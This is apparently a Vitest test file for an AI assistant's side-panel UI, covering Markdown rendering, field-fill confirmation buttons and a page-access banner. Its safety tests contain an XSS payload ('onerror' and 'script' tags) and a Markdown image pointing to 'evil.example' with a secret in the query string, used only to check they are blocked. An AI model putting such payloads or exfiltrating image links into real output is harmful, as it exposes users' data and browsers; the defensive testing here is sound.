// @vitest-environment jsdom
import { cleanup, render, screen } from '@testing-library/react';
import userEvent from '@testing-library/user-event';
import { afterEach, describe, expect, it, vi } from 'vitest';
import { FillControls, PageAccessBanner } from './FillControls';
import { Markdown } from './Markdown';

afterEach(() => {
  cleanup();
  vi.restoreAllMocks();
});

describe('Markdown', () => {
  it('renders math with KaTeX', () => {
    const { container } = render(<Markdown text={'Next: $x^2+1$ and $$2x = 10$$'} />);
    expect(container.querySelector('.katex')).not.toBeNull();
  });

  it('renders code blocks with a Copy button that copies the code', async () => {
    const writeText = vi.fn(async () => {});
    Object.defineProperty(navigator, 'clipboard', { value: { writeText }, configurable: true });
    const { container } = render(<Markdown text={'```js\nconst a = [1, 2];\n```'} />);
    expect(container.querySelector('pre code')?.textContent).toContain('const a = [1, 2];');
    await userEvent.click(screen.getByRole('button', { name: 'Copy' }));
    expect(writeText).toHaveBeenCalledWith('const a = [1, 2];');
  });

  it('never renders raw HTML from the model', () => {
    const { container } = render(<Markdown text={'Hi <img src=x onerror="alert(1)"> there <script>alert(2)</script>'} />);
    expect(container.querySelector('img')).toBeNull();
    expect(container.querySelector('script')).toBeNull();
  });
});

describe('FillControls', () => {
  it('shows Yes / No for a pending fill and calls back', async () => {
    const onYes = vi.fn();
    const onNo = vi.fn();
    render(<FillControls pendingFill={{ text: 'Closed Won', replace: false }} canUndo={false} onYes={onYes} onNo={onNo} onUndo={() => {}} />);
    expect(screen.getByText('Put this in the field?')).toBeTruthy();
    await userEvent.click(screen.getByRole('button', { name: 'Yes' }));
    await userEvent.click(screen.getByRole('button', { name: 'No' }));
    expect(onYes).toHaveBeenCalled();
    expect(onNo).toHaveBeenCalled();
  });

  it('asks about replacing when the field already has text', () => {
    render(<FillControls pendingFill={{ text: 'x', replace: true }} canUndo={false} onYes={() => {}} onNo={() => {}} onUndo={() => {}} />);
    expect(screen.getByText("Replace what's in the field?")).toBeTruthy();
  });

  it('shows Undo after a fill', async () => {
    const onUndo = vi.fn();
    render(<FillControls pendingFill={null} canUndo onYes={() => {}} onNo={() => {}} onUndo={onUndo} />);
    await userEvent.click(screen.getByRole('button', { name: 'Undo fill' }));
    expect(onUndo).toHaveBeenCalled();
  });

  it('renders nothing when there is nothing to do', () => {
    const { container } = render(<FillControls pendingFill={null} canUndo={false} onYes={() => {}} onNo={() => {}} onUndo={() => {}} />);
    expect(container.innerHTML).toBe('');
  });
});

describe('PageAccessBanner', () => {
  it('explains when the page cannot be seen', () => {
    render(<PageAccessBanner access="none" />);
    expect(screen.getByText("I can't see this page (browser pages are off-limits), but I can still answer.")).toBeTruthy();
  });
  it('is empty when the page is readable', () => {
    const { container } = render(<PageAccessBanner access="ok" />);
    expect(container.innerHTML).toBe('');
  });
});

describe('Markdown safety', () => {
  it('never loads images from model output (shows the alt text instead)', () => {
    const { container } = render(<Markdown text={'See ![chart](https://evil.example/?q=secret)'} />);
    expect(container.querySelector('img')).toBeNull();
    expect(container.textContent).toContain('chart');
  });

  it('opens links in a new tab instead of replacing the panel', () => {
    const { container } = render(<Markdown text={'Read [the docs](https://example.com/help)'} />);
    const a = container.querySelector('a')!;
    expect(a.getAttribute('target')).toBe('_blank');
    expect(a.getAttribute('rel')).toBe('noopener noreferrer');
  });
});
